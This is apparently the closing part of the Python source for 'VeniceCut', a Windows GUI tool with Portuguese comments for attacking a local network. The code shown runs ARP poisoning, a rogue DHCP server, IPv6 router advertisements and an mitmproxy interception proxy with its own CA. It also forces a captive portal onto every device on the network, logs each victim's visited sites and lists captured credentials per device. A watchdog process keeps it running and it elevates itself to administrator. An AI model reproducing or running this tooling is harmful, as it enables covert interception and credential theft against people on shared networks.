        app_id = self.apps_tv.get(sel[0]).split()[0]
        threading.Thread(target=self.e.tv_abrir_app, args=(ip, app_id),
                         daemon=True).start()

    def do_tv_youtube(self):
        ip = self._tv_alvo()
        if not ip:
            messagebox.showinfo("TV / Cast", "Selecione um aparelho na tabela.")
            return
        threading.Thread(target=self.e.tv_youtube, args=(ip,),
                         daemon=True).start()

    def do_proxy(self):
        if self.e.proxy_active:
            self.e.stop_proxy()
            self.proxy_btn.config(text="Ativar proxy")
            self.lbl_proxy.config(text="Proxy parado.")
            return
        if self.e.start_proxy():
            self.proxy_btn.config(text="Desativar proxy")
            self.lbl_proxy.config(text=f"Proxy ligado em {self.e.my_ip}:"
                                       f"{self.e.proxy_porta}. Configure isso no Wi-Fi "
                                       f"do aparelho e instale a CA pela pasta do "
                                       f"certificado.")
        else:
            self.lbl_proxy.config(text="Falha ao ligar. Veja a aba Registro.")

    def do_matar_mitm(self):
        self.e.matar_mitm()
        self.proxy_btn.config(text="Ativar proxy")
        self.lbl_proxy.config(text="mitmdump encerrado. Pode ativar de novo.")

    def do_instalar_mitm(self):
        self.lbl_proxy.config(text="Instalando mitmproxy, aguarde...")

        def trabalho():
            r = run([sys.executable, "-m", "pip", "install", "mitmproxy"], 900)
            ok = bool(r and r.returncode == 0)
            achou = bool(self.e._mitmdump())
            if ok and achou:
                texto = "mitmproxy pronto. Pode ativar o proxy."
            elif ok:
                texto = "mitmproxy instalado. Feche e reabra o VeniceCut."
            else:
                texto = "Falha ao instalar. Veja o Registro."
            self.after(0, lambda: self.lbl_proxy.config(text=texto))
            self.e.add_log("mitmproxy instalado" if ok else "falha ao instalar mitmproxy")

        threading.Thread(target=trabalho, daemon=True).start()

    def do_cert(self):
        pasta = self.e.pasta_certificado()
        if not os.path.isdir(pasta):
            return messagebox.showinfo("Certificado", "Ative o proxy uma vez para "
                                                      "gerar a CA.")
        if IS_WIN:
            run(["explorer", pasta])
        else:
            run(["xdg-open", pasta])

    def do_har(self):
        n = self.e.export_har()
        messagebox.showinfo("HAR", f"{n} entradas salvas em {HAR}")

    # ---- tabela
    def _row(self, iid, valores, tags=()):
        if self.tree.exists(iid):
            self.tree.item(iid, values=valores, tags=tags)
        else:
            self.tree.insert("", "end", iid=iid, values=valores, tags=tags)

    def refresh(self):
        with self.e.lock:
            dados = list(self.e.devices.values())
        vistos = set()

        # iid da linha = MAC (estavel), nao o IP: um aparelho (iPhone/Android
        # com DHCP renovando o lease, por exemplo) que troca de IP continua
        # na mesma linha da tabela em vez de abrir uma linha nova.
        self._row(self.e.my_mac, (self.e.my_ip, self.e.my_mac, "ESTE PC", "-",
                                 "voce esta aqui", "-", "-", "VOCE"), ("me",))
        vistos.add(self.e.my_mac)
        self._row(self.e.gw_mac, (self.e.gw_ip, self.e.gw_mac,
                                 "HOTSPOT" if self.e.hotspot else "roteador", "-",
                                 "-", "-", "-", "gateway"), ("gw",))
        vistos.add(self.e.gw_mac)

        down_total = up_total = 0
        for d in sorted(dados, key=lambda x: ipaddress.ip_address(x.ip)):
            pu, pd = self.prev.get(d.mac, (d.up, d.down))
            du = max(0, d.up - pu) * 8 / 1000
            dd = max(0, d.down - pd) * 8 / 1000
            self.prev[d.mac] = (d.up, d.down)
            up_total += du
            down_total += dd
            rotulo = d.apelido or d.hostname or d.dhcp_name or ""
            self._row(d.mac, (d.ip, d.mac, d.vendor, d.modelo or "-", rotulo,
                             f"{dd:.0f}", f"{du:.0f}", ESTADOS.get(d.state, d.state)),
                      (d.state,) if d.state != "ok" else ())
            vistos.add(d.mac)

        for iid in self.tree.get_children():
            if iid not in vistos:
                self.tree.delete(iid)

        sel = [i for i in self.tree.selection() if i in vistos]
        if tuple(sel) != tuple(self.tree.selection()):
            self.tree.selection_set(sel)
        self.ficha()

        # restore_all() pode desligar DHCP falso/RA/Portal sozinho (ver os
        # comentarios la); sem isto os checkboxes/label ficavam mostrando
        # ligado enquanto o recurso ja tinha parado de verdade.
        if self.chk_dhcp.get() != self.e.dhcp_rogue:
            self.chk_dhcp.set(self.e.dhcp_rogue)
        if self.chk_ra.get() != self.e.ra_ativo:
            self.chk_ra.set(self.e.ra_ativo)
        if not self.e.portal_on and self.lbl_portal.cget("text").startswith(
                "Portal ativo"):
            self.lbl_portal.config(text="Portal desligado.")

        while len(self.logbox.get("1.0", "end").splitlines()) - 1 < len(self.e.log):
            for ln in self.e.log[self.tam_log:]:
                self.logbox.insert("end", ln + "\n")
            self.tam_log = len(self.e.log)
            self.logbox.see("end")

        novos = self.e.diag_buf[self.diag_lido:]
        if novos:
            self.diag_lido = len(self.e.diag_buf)
            self.diagbox.insert("end", "\n".join(novos) + "\n")
            if int(self.diagbox.index("end-1c").split(".")[0]) > 3000:
                self.diagbox.delete("1.0", "500.0")
            self.diagbox.see("end")

        self._sites()
        self._creds()
        apps = ",".join(self.e.apps_ativos) or "-"
        self.status.set(f"↓ {down_total:.0f} kbit/s   ↑ {up_total:.0f} kbit/s   "
                        f"relay {self.e.fwd_pkts}   veneno ok {self.e.arp_ok}   "
                        f"sinkhole {self.e.sinkhole}   direto {self.e.arp_falhou}   "
                        f"perdidos {self.e.perdidos}   fila {self.e.envio.qsize()}   "
                        f"captura {'LIGADA' if self.e.sniff_on else 'PARADA'}   "
                        f"forte {'ON' if self.e.modo_forte else 'OFF'}   "
                        f"dhcp {'ON' if self.e.dhcp_rogue else 'OFF'}   "
                        f"ra {'ON' if self.e.ra_ativo else 'OFF'}   "
                        f"proxy {'ON:' + str(self.e.proxy_porta) if self.e.proxy_active else 'OFF'}   "
                        f"apps: {apps}")
        self.after(1000, self.refresh)

    def _limpar_sites(self):
        for i in self.sites.get_children():
            self.sites.delete(i)

    def _sites(self):
        ver = self.ver_ruido.get()
        existentes = set(self.sites.get_children())
        for ts, ip, host, url, ruido in self.e.site_log[-80:]:
            if ruido and not ver:
                continue
            iid = f"{ts:.3f}|{host}"
            if iid in existentes:
                continue
            d = self.e.devices.get(ip)
            ap = (d.apelido or d.hostname) if d else ""
            self.sites.insert("", 0, iid=iid,
                              values=(time.strftime("%H:%M:%S", time.localtime(ts)),
                                      ip, ap or "-", url or host),
                              tags=("ruido",) if ruido else ())
        for extra in self.sites.get_children()[400:]:
            self.sites.delete(extra)

    def _creds(self):
        existentes = set(self.creds_tv.get_children())
        for ts, ip, mac, tipo, dado in self.e.cred_log[-60:]:
            iid = f"{ts:.3f}|{ip}|{dado[:40]}"
            if iid in existentes:
                continue
            self.creds_tv.insert("", 0, iid=iid,
                                 values=(time.strftime("%H:%M:%S", time.localtime(ts)),
                                         ip, tipo, dado))
        for extra in self.creds_tv.get_children()[300:]:
            self.creds_tv.delete(extra)

    # ---- ficha
    def _sig_ficha(self, d):
        return (d.ip, d.mac, d.vendor, d.modelo, d.hostname, d.dhcp_name,
                d.apelido, d.state, tuple(d.ports), d.cert, len(d.creds), d.ua,
                len(d.sites))

    def _delta_conns(self, d):
        novas = []
        for ts, dst, nome, porta, proto in d.conexoes[-40:]:
            chave = (ts, dst, porta)
            if chave in self._conns_vistas:
                continue
            self._conns_vistas.add(chave)
            novas.append((ts, dst, nome, porta, proto))
        for ts, dst, nome, porta, proto in novas:
            self.detalhe.insert(
                "end", "%s  %s/%s  %s (%s)\n" % (
                    time.strftime("%H:%M:%S", time.localtime(ts)),
                    proto, porta, nome or "-", dst))
        if novas:
            self.detalhe.see("end")

    def ficha(self, forcar=False):
        sel = self.tree.selection()
        if not sel:
            return
        iid = sel[0]
        with self.e.lock:
            d = next((x for x in self.e.devices.values() if x.mac == iid), None)
        if not d:
            if forcar or self._ficha_sig != ("fixo", iid):
                self._ficha_sig = ("fixo", iid)
                self.detalhe.delete("1.0", "end")
                if iid == self.e.my_mac:
                    rotulo = f"{self.e.my_ip}\n(este PC)"
                elif iid == self.e.gw_mac:
                    rotulo = f"{self.e.gw_ip}\n(roteador)"
                else:
                    rotulo = f"{iid}\n(aparelho desconhecido)"
                self.detalhe.insert("end", rotulo)
            return
        sig = self._sig_ficha(d)
        if forcar or sig != self._ficha_sig:
            self._ficha_sig = sig
            self._conns_vistas = set()
            self.detalhe.delete("1.0", "end")
            self.detalhe.insert(
                "end",
                f"IP        : {d.ip}\nMAC       : {d.mac}\n"
                f"Fabricante: {d.vendor or '-'}\nModelo    : {d.modelo or '-'}\n"
                f"Host      : {d.hostname or '-'}\nDHCP      : {d.dhcp_name or '-'}\n"
                f"Apelido   : {d.apelido or '-'}\nEstado    : {d.state}\n"
                f"Portas    : {','.join(str(p) for p in d.ports) or '-'}\n"
                f"Cert      : {d.cert or '-'}\n"
                f"Creds     : {len(d.creds)}\n\nUser-Agent:\n{d.ua or '-'}\n")
            dominios = [s for _, s, _, r in d.sites[-30:] if not r]
            if dominios:
                self.detalhe.insert("end", "\nDominios:\n")
                for nome in dict.fromkeys(dominios):
                    self.detalhe.insert("end", f"  {nome}\n")
            self.detalhe.insert("end", "\nConexoes:\n")
            self._delta_conns(d)
            if d.creds:
                self.detalhe.insert("end", "\nCredenciais:\n")
                for ts, tipo, dado in d.creds[-10:]:
                    self.detalhe.insert(
                        "end", f"{time.strftime('%H:%M:%S', time.localtime(ts))}"
                               f"  [{tipo}] {dado[:60]}\n")
        else:
            self._delta_conns(d)

    def do_portal(self):
        ok, msg = self.e.portal_ligar(self.ent_portal.get())
        self.lbl_portal.config(
            text=(f"Portal ativo: {self.e.portal_url}  |  captura automatica: "
                  f"TODO aparelho ja conectado e quem entrar na rede depois "
                  f"cai sozinho aqui, sem precisar clicar em nada. Enquanto "
                  f"um aparelho esta 'preso' no portal, ele so navega por "
                  f"DNS(53)/HTTP(80) - o resto (incluindo HTTPS) fica "
                  f"bloqueado de proposito ate ele bater na pagina. "
                  f"Celular/PC abrem a tela sozinhos; muita Smart TV nao tem "
                  f"navegador pra isso - nesse caso ela so vai parecer sem "
                  f"internet (esperado, e a mesma limitacao de um portal "
                  f"cativo de roteador de verdade). Veja a aba Diagnostico "
                  f"(tag [portal]) pra ver quem foi capturado e confirmar "
                  f"que bateu no servidor.")
            if ok else msg)
        if ok:
            self.e.add_log(f"portal ligado: {self.e.portal_url}")

    def do_portal_off(self):
        self.e.portal_desligar()
        self.lbl_portal.config(text="Portal desligado.")

    def fechar(self):
        self.e.shutdown()
        time.sleep(0.3)
        self.destroy()


def interfaces():
    lst = []
    try:
        from scapy.arch.windows import get_windows_if_list
        for i in get_windows_if_list():
            for ip in i.get("ips", []):
                if ":" in ip:
                    continue
                lst.append((i.get("name", ""), i.get("description", ""), ip))
    except Exception:
        try:
            for i in conf.ifaces.values():
                ip = getattr(i, "ip", None)
                if ip and ":" not in ip:
                    lst.append((i.name, getattr(i, "description", ""), ip))
        except Exception:
            pass
    return lst


VPN = re.compile(r"vpn|nord|radmin|tap|tun|wintun|wireguard|zerotier|tailscale", re.I)


def escolher_iface(forcada=None):
    lista = interfaces()
    if forcada:
        for n, d, ip in lista:
            if forcada.lower() in n.lower() or forcada in ip:
                return n, ip
    for n, d, ip in lista:
        if ip.startswith(HOTSPOT):
            return n, ip
    try:
        nome = conf.route.route("8.8.8.8")[0]
        for n, d, ip in lista:
            if n == nome and not VPN.search(d + n):
                return n, ip
    except Exception:
        pass
    cand = [(n, ip) for n, d, ip in lista
            if re.match(r"^(192\.168\.|10\.|172\.(1[6-9]|2\d|3[01])\.)", ip)
            and not VPN.search(d + n)]
    if cand:
        cand.sort(key=lambda x: 0 if x[1].startswith("192.168.") else 1)
        return cand[0]
    return None, None


def prefixo(ip):
    try:
        r = run(["powershell", "-NoProfile", "-Command",
                 f"(Get-NetIPAddress -IPAddress {ip}).PrefixLength"], 10)
        n = int(re.search(r"\d+", r.stdout).group())
        if 8 <= n <= 32:
            return n
    except Exception:
        pass
    return 24


def rede_local(ip):
    try:
        return str(ipaddress.ip_network(f"{ip}/{prefixo(ip)}", strict=False))
    except Exception:
        return ".".join(ip.split(".")[:3]) + ".0/24"


def main():
    global DIAG
    ap = argparse.ArgumentParser(description="VeniceCut")
    ap.add_argument("-i", "--iface")
    ap.add_argument("-g", "--gw")
    ap.add_argument("-m", "--gwmac")
    ap.add_argument("-n", "--net")
    ap.add_argument("--fwd", choices=("auto", "python", "sistema"), default="auto")
    args = ap.parse_args()

    if IS_WIN and not admin_ok():
        import ctypes
        # Empacotado: sys.executable JA E o venicut.exe - rodar ele de
        # novo passando o proprio .exe como "parametro" (como o ramo de
        # baixo faz pro caso python venicut.py) abriria o .exe como se
        # fosse um argumento de linha de comando, nao um relancamento.
        if FROZEN:
            ctypes.windll.shell32.ShellExecuteW(
                None, "runas", sys.executable, " ".join(sys.argv[1:]), None, 1)
        else:
            ctypes.windll.shell32.ShellExecuteW(
                None, "runas", sys.executable,
                '"%s" %s' % (os.path.abspath(__file__), " ".join(sys.argv[1:])), None, 1)
        sys.exit(0)

    nome, meu_ip = escolher_iface(args.iface)
    if not nome:
        print("Nenhuma interface de LAN. Use -i.")
        sys.exit(1)
    minha_mac = get_if_hwaddr(nome)
    cidr = args.net or rede_local(meu_ip)

    DIAG = lambda msg, nivel="info": None

    if meu_ip.startswith(HOTSPOT):
        gw = meu_ip
        gw_mac = minha_mac
        args.fwd = "python"
        print(f"[i] MODO HOTSPOT: gateway e este PC ({gw}). Relay python.")
    else:
        gw = args.gw or _gateway_ip()
        gw_mac = args.gwmac or mac_gateway(gw, nome)
        gw = gw or GW_ESCOLHIDO or str(
            ipaddress.ip_network(cidr, strict=False).network_address + 1)
    if not gw_mac:
        _bssid = ""
        try:
            _w = subprocess.run(["netsh", "wlan", "show", "interfaces"], capture_output=True,
                                text=True, errors="replace", timeout=5, creationflags=CNW).stdout
            _mb = re.search(r"BSSID\s*:\s*([0-9a-fA-F]{2}(?::[0-9a-fA-F]{2}){5})", _w)
            if _mb:
                _bssid = _mb.group(1).lower()
        except Exception:
            pass

        _arq = os.path.join(BASE, "gwmac.json")
        _db = {}
        try:
            if os.path.exists(_arq):
                _db = json.load(open(_arq))
        except Exception:
            _db = {}
        _chave = _bssid or ("ip_" + gw)

        if _db.get(_chave) and str(_db[_chave]).count(":") == 5:
            gw_mac = _db[_chave]
            print("[arp] mac do gateway em cache para " + _chave)

        if not gw_mac:
            try:
                from scapy.all import ARP as _ARP, Ether as _ETH, srp as _SRP
                _r = _SRP(_ETH(dst="ff:ff:ff:ff:ff:ff") / _ARP(pdst=gw), timeout=2, verbose=0)
                if _r:
                    gw_mac = _r[0][1].hwsrc
            except Exception:
                pass

        if not gw_mac:
            for _ in range(4):
                # os.system() nao tem creationflags - sempre pisca um
                # console novo quando o programa roda sem console (exe
                # empacotado); subprocess.run com CNW nao pisca nada.
                try:
                    subprocess.run(["ping", "-n", "1", "-w", "500", gw],
                                   capture_output=True, timeout=3, creationflags=CNW)
                except Exception:
                    pass
                time.sleep(0.25)
                _saida = ""
                try:
                    _saida = subprocess.run(["arp", "-a", gw], capture_output=True, text=True, errors="replace",
                                            timeout=5, creationflags=CNW).stdout
                except Exception:
                    pass
                _m = re.search(r"(" + re.escape(gw) + r")\s+([0-9a-fA-F]{2}(?:[-:][0-9a-fA-F]{2}){5})", _saida)
                if _m:
                    gw_mac = _m.group(2).replace("-", ":").lower()
                    break

        if gw_mac:
            try:
                _db[_chave] = gw_mac
                json.dump(_db, open(_arq, "w"))
                print("[arp] mac do gateway descoberto e gravado para " + _chave)
            except Exception:
                pass

        if not gw_mac:
            print(f"Nao consegui o MAC do gateway {gw}. Use -m AA:BB:CC:DD:EE:FF")
            sys.exit(1)

    print(f"Interface: {nome}\nIP: {meu_ip}  Gateway: {gw} ({gw_mac})  Rede: {cidr}")
    db_init()

    eng = Engine(nome, nome, meu_ip, minha_mac, gw, gw_mac, args.fwd)

    # Sinal (Ctrl+C / taskkill sem /F / kill padrao) e saida normal do
    # interpretador (sys.exit, excecao nao tratada chegando ate aqui) -
    # cobertos aqui dentro do proprio processo. kill -9/taskkill /F
    # ("SIGKILL") NENHUM destes dois pega, porque o sistema operacional
    # mata o processo sem rodar nenhuma linha de Python - pra esse caso
    # existe o processo separado vc_watchdog.py, lancado logo abaixo.
    def _ao_sinal(signum, frame):
        eng.shutdown()
        os._exit(0)

    signal.signal(signal.SIGINT, _ao_sinal)
    signal.signal(signal.SIGTERM, _ao_sinal)
    if hasattr(signal, "SIGBREAK"):
        signal.signal(signal.SIGBREAK, _ao_sinal)
    atexit.register(eng.shutdown)

    eng.iniciar()

    try:
        flags = (subprocess.CREATE_NO_WINDOW | subprocess.DETACHED_PROCESS) if IS_WIN else 0
        if FROZEN:
            # Empacotado nao tem python.exe separado pra chamar
            # vc_watchdog.py - lanca o PROPRIO venicut.exe de novo com a
            # flag --watchdog (ver o dispatch no __main__ abaixo), que
            # cai direto em vc_watchdog.main() sem abrir nenhuma janela.
            cmd_watchdog = [sys.executable, "--watchdog", str(os.getpid()), ESTADO_WATCHDOG]
        else:
            cmd_watchdog = [sys.executable, WATCHDOG_SCRIPT, str(os.getpid()), ESTADO_WATCHDOG]
        subprocess.Popen(
            cmd_watchdog,
            creationflags=flags, close_fds=True, cwd=BASE,
            stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL,
            start_new_session=not IS_WIN)
        print(f"[i] watchdog de rede ativo, vigiando pid={os.getpid()}")
    except Exception as e:
        print(f"[aviso] nao consegui iniciar o watchdog de rede: {e}")

    App(eng, cidr).mainloop()


if __name__ == "__main__":
    # venicut.exe empacotado se relanca com --watchdog pra virar o
    # proprio processo-vigia (ver main(), acima) - precisa ser
    # verificado ANTES de qualquer coisa de GUI/elevacao, porque quem
    # lanca este modo e o processo principal ja elevado, e abrir outro
    # prompt de UAC ou outra janela Tkinter aqui seria errado.
    if len(sys.argv) >= 2 and sys.argv[1] == "--watchdog":
        import vc_watchdog
        if FROZEN:
            vc_watchdog.LOG_PATH = os.path.join(BASE, "vc_watchdog.log")
        sys.argv = sys.argv[1:]
        vc_watchdog.main()
    else:
        main()
